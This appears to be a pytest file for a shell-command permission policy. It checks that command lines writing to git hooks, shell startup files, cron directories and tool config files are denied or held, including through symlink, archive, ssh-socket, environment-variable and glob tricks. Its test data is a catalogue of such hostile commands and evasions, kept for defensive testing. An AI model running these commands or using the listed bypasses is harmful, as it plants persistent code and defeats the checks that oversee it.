            "ruby -i -C .git -C hooks /tmp/s.rb pre-commit",
            "ruby -i -C.git -Chooks /tmp/s.rb pre-commit",
        ],
    )
    def test_it_is_denied_as_a_write(self, command: str) -> None:
        for policy in POLICIES:
            _written(policy, command)

    @pytest.mark.parametrize(
        "command",
        [
            "ruby -i -C src /tmp/s.rb a.rb",
            # perl's -x takes its directory only attached: .git is the script here
            "perl -i.bak -x .git s.pl hooks/pre-commit",
        ],
    )
    def test_ordinary_use_is_allowed(self, command: str) -> None:
        _allowed(command)


class TestSshNamesTheLineGives:
    """ssh drops a backslash in a forwarded path, and a ControlPath's ``%k`` and ``%r`` are
    the host key alias and the user the line's ``-o`` settings give."""

    @pytest.mark.parametrize(
        "command",
        [
            "ssh -L '\\.git/hooks/pre-commit:localhost:22' -N host",
            "ssh -L '.git\\/hooks/pre-commit:localhost:22' -N host",
            "ssh -o 'LocalForward \\.git/hooks/x localhost:22' -N host",
            "ssh -L '/et\\c/cron.d/x:localhost:22' -N host",
            "ssh -M -o HostKeyAlias=rc -S '~/.bash%k' anyhost",
            "ssh -M -S '~/.bash%r' -o User=rc host",
            "ssh -M -S '~/.bash%r' -oUser=rc host",
            "ssh -M -S '%d/.bash%r' -o User=rc host",
        ],
    )
    def test_it_is_denied_as_a_write(self, command: str) -> None:
        for policy in POLICIES:
            _written(policy, command)

    def test_too_many_names_are_held(self) -> None:
        users = " ".join(f"-o User=u{i}" for i in range(6))
        aliases = " ".join(f"-o HostKeyAlias=a{i}" for i in range(6))
        _held(f"ssh -M -S '/tmp/%r-%k' {users} {aliases} host")

    @pytest.mark.parametrize(
        "command",
        [
            "ssh -M -S '/tmp/cm-%k' -o HostKeyAlias=x host",
            "ssh -M -S '/tmp/cm-%r@%h' -o User=git host",
            "ssh -L /tmp/s.sock:localhost:22 -N host",
        ],
    )
    def test_ordinary_use_is_allowed(self, command: str) -> None:
        _allowed(command)


class TestSystemdRunDirectoriesSecondRound:
    """A ``-`` before WorkingDirectory makes a missing directory no error: the command may
    run where it would have run anyway."""

    @pytest.mark.parametrize(
        "command",
        [
            "systemd-run -p WorkingDirectory=-/nonexistent cp x etc/cron.d/job",
            "systemd-run -p WorkingDirectory=-/nonexistent cp x etc/profile.d/x.sh",
            "systemd-run -p WorkingDirectory=-/x/%h cp x etc/cron.d/job",
        ],
    )
    def test_it_is_denied_as_a_write(self, command: str) -> None:
        for policy in (ALLOW, OPEN):
            _written(policy, command)

    def test_ordinary_use_is_allowed(self) -> None:
        _allowed("systemd-run -p WorkingDirectory=-/srv/app cp x out.txt")

    @pytest.mark.timing
    def test_many_home_tokens_are_held_at_once(self) -> None:
        import time

        start = time.perf_counter()
        _held("systemd-run -p StandardOutput=file:/tmp/" + "%h" * 20 + " true")
        assert time.perf_counter() - start < 5


class TestFirejailSecondRound:
    @pytest.mark.parametrize(
        "command",
        [
            "firejail --dbus-log=.git/hooks/pre-commit true",
            "firejail --dbus-user=filter --dbus-user.log --dbus-log=.git/hooks/pre-commit true",
            "firejail --dbus-log=/etc/cron.d/job true",
        ],
    )
    def test_the_dbus_log_is_a_write(self, command: str) -> None:
        for policy in (ALLOW, OPEN):
            _written(policy, command)

    @pytest.mark.parametrize(
        "command",
        ["firejail --frobnicate=1 true", "firejail --frobnicate true", "firejail -x true"],
    )
    def test_an_option_it_does_not_know_is_refused(self, command: str) -> None:
        decision = OPEN.decide(command)
        assert (decision.verdict, decision.rule) == ("deny", "unanalyzable"), command

    @pytest.mark.parametrize(
        "command",
        [
            "cp p.profile ~/.config/firejail/default.profile && firejail cp u ~/x.service",
            "cp p.profile ~/.config/firejail/cp.profile && firejail cp u ~/x.service",
            "echo x > ~/.config/firejail/evil.profile; firejail --profile=:evil true",
        ],
    )
    def test_a_profile_the_line_writes_is_held(self, command: str) -> None:
        _held(command)

    @pytest.mark.parametrize(
        "command",
        [
            "cp p.profile ~/.config/firejail/default.profile && firejail --noprofile true",
            "firejail --net=none true",
            "firejail --private=/tmp/p true",
        ],
    )
    def test_ordinary_use_is_allowed(self, command: str) -> None:
        _allowed(command)


class TestOpensslPathsSecondRound:
    @pytest.mark.parametrize(
        "command",
        [
            'openssl base64 -d -in p.b64 -out "$PWD/.git/hooks/pre-commit"',
            'openssl base64 -d -in p.b64 -out "${HOME}/.bashrc"',
            'openssl base64 -d -in p.b64 -out "$HOME/.bashrc"',
            "openssl srp -srpvfile .git/hooks/pre-commit -add u",
            "openssl srp -srpvfile=.git/config -add u",
        ],
    )
    def test_it_is_denied_as_a_write(self, command: str) -> None:
        for policy in (ALLOW, OPEN):
            _written(policy, command)

    def test_a_directory_the_line_changes_is_held(self) -> None:
        _held('cd .git && openssl base64 -d -in p -out "$PWD/config"')

    @pytest.mark.parametrize(
        "command",
        [
            'openssl base64 -d -in p -out "$HOME/notes.txt"',
            "openssl srp -srpvfile passwd.srpv -list",
        ],
    )
    def test_ordinary_use_is_allowed(self, command: str) -> None:
        _allowed(command)


class TestCpioAndPax:
    """cpio and pax write an archive, a directory they copy into, or the members of an
    archive they extract, which may be at absolute paths."""

    @pytest.mark.parametrize(
        "command",
        [
            "pax -rw pre-commit .git/hooks",
            "pax -w -f .git/config src",
            "cd .git/hooks && pax -r -f a.pax",
            "echo pre-commit | cpio -p .git/hooks",
            "cpio -pd .git/hooks < list",
            "echo x | cpio -p -D .git hooks",
            "cpio -i -D .git/hooks < a.cpio",
            "find . | cpio -o -F .git/config",
            "find . | cpio -o -O .git/config",
        ],
    )
    def test_it_is_denied_as_a_write(self, command: str) -> None:
        for policy in (ALLOW, OPEN):
            _written(policy, command)

    @pytest.mark.parametrize(
        "command",
        [
            "cpio -i < a.cpio",
            "cpio -i --insecure < a",
            "cpio -i -r < a",
            "cpio --frob -i < a",
            "pax -r -f a.pax",
            "pax -r -f a.pax -s ,^,.git/hooks/,",
            "pax -q x",
        ],
    )
    def test_names_the_archive_gives_are_held(self, command: str) -> None:
        _held(command)

    @pytest.mark.parametrize(
        "command",
        [
            "cpio -i --no-absolute-filenames < a.cpio",
            "cpio -idmv --no-absolute-filenames < a.cpio",
            "cpio -it < a.cpio",
            "find . | cpio -o > out.cpio",
            "echo x | cpio -p dist",
            "pax -w -f out.pax src",
            "pax -rw src dist",
            "pax -f a.pax",
        ],
    )
    def test_ordinary_use_is_allowed(self, command: str) -> None:
        _allowed(command)


class TestLinksOtherCopiersCarry:
    """rsync and ditto copy a link as a link; cpio, pax and an archive packed and unpacked
    on the line may too."""

    @pytest.mark.parametrize(
        "command",
        [
            "ln -s .git/hooks h && rsync -a h g && cp evil g/pre-commit",
            "ln -s .git/hooks h && rsync -l h g && cp evil g/pre-commit",
            "ln -s .git/hooks h && rsync -a h/ g && cp evil g/pre-commit",
            "ln -s .git/hooks d/h && rsync -a d/ e && cp evil e/h/pre-commit",
            "ln -s .git/hooks h && ditto h g && cp evil g/pre-commit",
        ],
    )
    def test_it_is_followed(self, command: str) -> None:
        for policy in (ALLOW, OPEN):
            _written(policy, command)

    @pytest.mark.parametrize(
        "command",
        [
            "ln -s .git/hooks h; echo h | cpio -p g; cp evil g/h/pre-commit",
            "ln -s .git/hooks h; pax -rw h g; cp evil g/h/pre-commit",
            "ln -s .git/hooks h && zip -y z.zip h && unzip z.zip -d g && cp evil g/h/pre-commit",
        ],
    )
    def test_a_link_an_archive_may_carry_is_held(self, command: str) -> None:
        _held(command)

    @pytest.mark.parametrize(
        "command",
        [
            "rsync -a src/ build/ && cp x build/y",
            "tar xzf node.tgz && ln -s node-v20 node && cp x node/bin/y",
            "ln -s ../shared lib && rsync -a src/ build/ && cp x build/y",
            "ln -sf ../shared lib && cpio -i --no-absolute-filenames < a && cp x y",
        ],
    )
    def test_ordinary_use_is_allowed(self, command: str) -> None:
        _allowed(command)


class TestOptionsFromTheEnvironmentSecondRound:
    """pigz reads GZIP and PIGZ, lzop LZOP, lbzip2 LBZIP2, BZIP2 and BZIP, and valgrind
    VALGRIND_OPTS and a ``.valgrindrc`` in the working or home directory."""

    @pytest.mark.parametrize(
        "command",
        [
            "LBZIP2='-S x' lbzip2 f",
            "PIGZ=-9 pigz f",
            "VALGRIND_OPTS=--log-file=.git/hooks/pre-commit valgrind ls",
            "echo --log-file=.git/hooks/pre-commit > .valgrindrc; valgrind ls",
            "echo x > ~/.valgrindrc && valgrind ls",
            "cp opts d/.valgrindrc; cd d && valgrind ls",
        ],
    )
    def test_it_is_held(self, command: str) -> None:
        _held(command)

    @pytest.mark.parametrize(
        "command",
        [
            "PIGZ='-S rc' pigz -k ~/.bash",
            "GZIP='-S rc' pigz -k ~/.bash",
            "export PIGZ='-S rc'; pigz -k ~/.bash",
            "LZOP='-p.git/hooks' lzop x",
        ],
    )
    @pytest.mark.parametrize("policy", [ALLOW, OPEN], ids=["allow", "open"])
    def test_a_value_the_line_shows_is_read(self, policy: ShellCommandPolicy, command: str) -> None:
        _written(policy, command)

    @pytest.mark.parametrize(
        "command",
        [
            "valgrind --leak-check=full ./a.out",
            "echo x > .valgrindrc",
            "pigz -k notes.txt",
            ". ./env.sh && cp a b",
            "X=1 cp a b",
            "cp -r src dist && valgrind ./a.out",
        ],
    )
    def test_ordinary_use_is_allowed(self, command: str) -> None:
        _allowed(command)


class TestReadingsPastABudget:
    """What would take too long to read is held: in-place suffixes by directories, and a
    ``curl -O`` URL's names by output directories."""

    def test_in_place_suffixes_are_held(self) -> None:
        suffixes = " ".join(f"-i.s{i}" for i in range(6))
        _held(f"perl {suffixes} -xd0 -xd1 -xd2 s.pl f")
        _held(f"ruby {suffixes} -Cd0 -Cd1 -Cd2 s.rb f")

    def test_curl_names_are_held(self) -> None:
        directories = " ".join(f"--output-dir d{i}" for i in range(5))
        _held(f"curl -O {directories} http://h/[1-250]")
        _allowed("curl -O --output-dir dl http://h/[1-250]")

    @pytest.mark.timing
    @pytest.mark.parametrize("letter", ["x", "C"])
    def test_many_suffixes_and_directories_take_little_time(self, letter: str) -> None:
        import time

        program, script = ("perl", "s.pl") if letter == "x" else ("ruby", "s.rb")
        words = [f"-i.s{i}" for i in range(100)] + [f"-{letter}d{i}" for i in range(100)]
        files = " ".join(f"f{i}" for i in range(100))
        start = time.perf_counter()
        _held(f"{program} {' '.join(words)} {script} {files}")
        assert time.perf_counter() - start < 5


# The third round of reviews: each line below was allowed, or asked about where 1.3.2
# denied it, by the third draft of 1.3.3. These fixes had no fourth review.


class TestFirejailAndValgrindPlacesKeepTheDenyList:
    """A write firejail or valgrind reads unasked is held and still read against
    ``redirect_deny``: the third draft only held it, which asked where 1.3.2 denied."""

    @pytest.mark.parametrize(
        "command",
        [
            "cp -r payload/. ~; firejail --version",
            "rsync -a payload/ ~/; firejail --version",
            "cp -r payload/. /; firejail --version",
            "firejail true; cp -r payload/. ~",
            "firejail true; cp -r payload/. ~/.config",
            "cp -r prof ~/.config/; firejail ls",
            "valgrind true; echo x > .git/hooks/.valgrindrc",
            "valgrind true; echo x > ~/.ssh/.valgrindrc",
        ],
    )
    def test_it_is_denied(self, command: str) -> None:
        for policy in (ALLOW, OPEN):
            _written(policy, command)

    @pytest.mark.parametrize(
        "command",
        [
            "echo x > ~/.config/firejail/default.profile; firejail make",
            "echo x > .valgrindrc; valgrind ls",
        ],
    )
    def test_its_own_places_are_still_held(self, command: str) -> None:
        _held(command)


class TestLinksToAbsoluteNames:
    """A link named by an absolute path, or by ``./``, is followed as a relative one is."""

    @pytest.mark.parametrize(
        "command",
        [
            "ln -s /etc/cron.d /tmp/c; cp job /tmp/c/x",
            "ln -s /srv/app/.git/hooks /tmp/h; cp evil /tmp/h/pre-commit",
            "ln -s /srv/.git/hooks /tmp/h; mv /tmp/h /tmp/g; cp evil /tmp/g/pre-commit",
            "ln -s /srv/.git/hooks h; cp -a h /tmp/g/; cp evil /tmp/g/h/pre-commit",
            "ln -s /srv/.git/hooks h; rsync -a h /tmp/g/; cp evil /tmp/g/h/pre-commit",
            "ln -s .git/hooks ./h; cp evil ./h/pre-commit",
        ],
    )
    def test_it_is_denied(self, command: str) -> None:
        for policy in (ALLOW, OPEN):
            _written(policy, command)

    @pytest.mark.parametrize(
        "command",
        ["ln -s /opt/tools /tmp/t; cp x /tmp/t/y", "ln -s ../shared lib && cp x lib/y"],
    )
    def test_ordinary_use_is_allowed(self, command: str) -> None:
        _allowed(command)


class TestToolsByOtherNames:
    """zsh's ``=valgrind`` runs valgrind from the path, and Debian's valgrind wrapper runs
    ``valgrind.bin``: both are read as the tool (a deny rule still reads ``=rm`` as 1.2.0
    did)."""

    @pytest.mark.parametrize(
        "command",
        [
            "=valgrind --log-file=.git/hooks/pre-commit ls",
            "valgrind.bin --log-file=.git/hooks/pre-commit ls",
            "/opt/v/valgrind.bin --log-file=.git/hooks/pre-commit ls",
            "=unshare -w .git/hooks cp x pre-commit",
        ],
    )
    def test_its_writes_are_read(self, command: str) -> None:
        for policy in (ALLOW, OPEN):
            _written(policy, command)

    def test_the_program_an_option_names_is_read(self) -> None:
        decision = ALLOW.decide("=sort --compress-program='rm -rf /tmp/x' f")
        assert decision.verdict == "deny", decision

    def test_an_option_it_does_not_know_is_refused(self) -> None:
        decision = OPEN.decide("=firejail --frobnicate true")
        assert (decision.verdict, decision.rule) == ("deny", "unanalyzable"), decision

    @pytest.mark.parametrize(
        "command",
        [
            "echo x > .valgrindrc; =valgrind ls",
            "echo x > .valgrindrc; VALGRIND_LIB=x valgrind.bin ls",
            "echo x > ~/.config/firejail/default.profile; =firejail ls",
        ],
    )
    def test_its_places_are_held(self, command: str) -> None:
        _held(command)

    @pytest.mark.parametrize(
        "command", ["=valgrind ls", "=sort -o out.txt in.txt", "=firejail --noprofile make"]
    )
    def test_ordinary_use_is_allowed(self, command: str) -> None:
        _allowed(command)


class TestOptionGlobsOfEveryPython:
    """A versioned Python reads a planted glob before its script as Python does."""

    @pytest.mark.parametrize("command", ["python3.12 * x", "python2 *"])
    def test_it_is_held(self, command: str) -> None:
        _held(command, GLOB_RULE)

    @pytest.mark.parametrize("command", ["python3.12 script.py *.txt", "python3.12 -m venv v"])
    def test_ordinary_use_is_allowed(self, command: str) -> None:
        _allowed(command)


class TestPaxReadAsLinuxReadsIt:
    """Linux pax takes options after an operand (glibc's getopt), as macOS pax does not."""

    @pytest.mark.parametrize(
        "command", ["pax -rw evil .git -v", "pax -w evil -f .git/hooks/pre-commit"]
    )
    def test_it_is_denied(self, command: str) -> None:
        for policy in (ALLOW, OPEN):
            _written(policy, command)

    def test_a_link_it_copies_is_held(self) -> None:
        _held("ln -s /srv/.git/hooks h; pax -rw h /tmp/g -v; cp evil /tmp/g/h/pre-commit")

    @pytest.mark.parametrize(
        "command", ["pax -w -f out.pax src", "pax -w src -f out.pax", "pax -rw src dest"]
    )
    def test_ordinary_use_is_allowed(self, command: str) -> None:
        _allowed(command)


class TestSshDynamicForwardSockets:
    """``ssh -G -D /tmp/s`` reads a socket path, and ssh skips a forward's leading space."""

    @pytest.mark.parametrize(
        "command",
        [
            "ssh -D .git/hooks/pre-commit h",
            "ssh -o 'DynamicForward .git/hooks/pre-commit' h",
            "ssh -L ' .git/hooks/pre-commit:h:22' h",
            "ssh -L '\t.git/hooks/pre-commit:h:22' h",
        ],
    )
    def test_it_is_denied(self, command: str) -> None:
        for policy in (ALLOW, OPEN):
            _written(policy, command)

    @pytest.mark.parametrize(
        "command", ["ssh -D 1080 h", "ssh -D localhost:1080 h", "ssh -D /tmp/s/sock h"]
    )
    def test_ordinary_use_is_allowed(self, command: str) -> None:
        _allowed(command)


class TestAnOptionGlobPastTheBudget:
    """A glob too long to read is held, not dropped."""

    UNREAD = ShellCommandPolicy(default="allow", read_deny=())

    def test_it_is_held(self) -> None:
        decision = self.UNREAD.decide("perl -" + "*" * 1100 + " x.pl")
        assert (decision.verdict, decision.rule) == ("deny", GLOB_RULE), decision


class TestCurlFileUrlFragments:
    """curl drops a ``file:`` URL's query and fragment before it opens the path."""

    @pytest.mark.parametrize(
        "command",
        [
            "curl -T evil 'file:///home/u/.bashrc#x'",
            "curl -T evil 'file:///home/u/.bashrc?x=1'",
            "curl -T evil 'file:///srv/app/.git/config#a?b'",
            "curl --upload-file evil 'file:///home/u/.bashrc#x'",
        ],
    )
    def test_it_is_denied(self, command: str) -> None:
        for policy in (ALLOW, OPEN):
            _written(policy, command)

    @pytest.mark.parametrize(
        "command", ["curl -T out 'file:///tmp/out#x'", "curl -T f 'https://h/up#x'"]
    )
    def test_ordinary_use_is_allowed(self, command: str) -> None:
        _allowed(command)


class TestADoubleDashTakenAsAValue:
    """A ``--`` that an option takes as its value ends no options: ``sort -o -- *`` writes
    to ``--`` and reads the glob's names as options."""

    @pytest.mark.parametrize(
        "command",
        [
            "python3 -W -- *",
            "python3 -X -- *",
            "perl -I -- *",
            "sort -o -- *",
            "gsort -o -- *",
            "curl -o -- *",
            "tar -f -- *",
            "gzip -S -- *",
        ],
    )
    def test_it_is_held(self, command: str) -> None:
        _held(command, GLOB_RULE)

    @pytest.mark.parametrize(
        "command",
        [
            "cp -v -- * dist/",
            "mv -f -- * dist/",
            "tar czf a.tgz -- *",
            "gzip -k -- *",
            "sort -r -- *",
            "python3 -- *",
        ],
    )
    def test_ordinary_use_is_allowed(self, command: str) -> None:
        _allowed(command)


class TestOptionListValues:
    """A value the line gives an option list (GZIP, XZ_OPT, UNZIP, TAR_OPTIONS) is read in
    front of the program's own words; the command stays held either way."""

    @pytest.mark.parametrize(
        "command",
        [
            "XZ_OPT='-S rc' xz -k ~/.bash",
            "GZIP='-S rc' gzip -k ~/.bash",
            "export GZIP='-S rc'; gzip -k ~/.bash",
            "UNZIP='-d .git' unzip a.zip",
            "UNZIPOPT=-d.git unzip a.zip",
        ],
    )
    def test_it_is_denied(self, command: str) -> None:
        for policy in (ALLOW, OPEN):
            _written(policy, command)

    @pytest.mark.parametrize(
        "command",
        ["GZIP=-9 gzip f", "XZ_OPT=-9 xz -k f", "GZIP=-k gzip f", 'GZIP="$G" gzip f'],
    )
    def test_it_is_still_held(self, command: str) -> None:
        _held(command)


class TestEquivalenceClassesUnderDotGlobbing:
    """``[[=.=]]`` and ``[[.-.]]`` end where the shell ends them: at their own ``=]`` / ``.]``."""

    @pytest.mark.parametrize(
        "command",
        [
            "shopt -s dotglob; cp evil ~/[[=.=]]bashrc",
            "shopt -s dotglob; cp evil ~/[[.-.][=.=]]bashrc",
        ],
    )
    def test_it_is_denied(self, command: str) -> None:
        for policy in (ALLOW, OPEN):
            _written(policy, command)

    def test_a_glob_after_a_bracket_keeps_its_end(self) -> None:
        _allowed("cp [A-Z]*.md docs/")


class TestLinksCarriedByEveryName:
    """A copy of the working directory carries every link the line made in it, and a glob
    or brace source may carry any of them."""

    @pytest.mark.parametrize(
        "command",
        [
            "ln -s /srv/.git/hooks h; cp -a . g; cp evil g/h/pre-commit",
            "ln -s /srv/.git/hooks h; cp -a ./ g; cp evil g/h/pre-commit",
            "ln -s /srv/.git/hooks h; cp -R . g; cp evil g/h/pre-commit",
            "ln -s /srv/.git/hooks h; rsync -a . g; cp evil g/h/pre-commit",
            "ln -s /srv/.git/hooks h; cp -a {h,x} g/; cp evil g/h/pre-commit",
        ],
    )
    def test_it_is_denied(self, command: str) -> None:
        for policy in (ALLOW, OPEN):
            _written(policy, command)

    @pytest.mark.parametrize(
        "command",
        [
            "ln -s /srv/.git/hooks h; cp -a h* g/; cp evil g/h/pre-commit",
            "ln -s /srv/.git/hooks d/h; cp -a d/* g; cp evil g/h/pre-commit",
        ],
    )
    def test_a_glob_source_is_held(self, command: str) -> None:
        _held(command)

    @pytest.mark.parametrize(
        "command",
        [
            "cp -a src/* dist/",
            "cp -r . /tmp/backup",
            "ln -s x y; cp -a . g; cp evil g/z",
            "ln -s /srv/app/data cur; cp -a cur/* backup/",
        ],
    )
    def test_ordinary_use_is_allowed(self, command: str) -> None:
        _allowed(command)
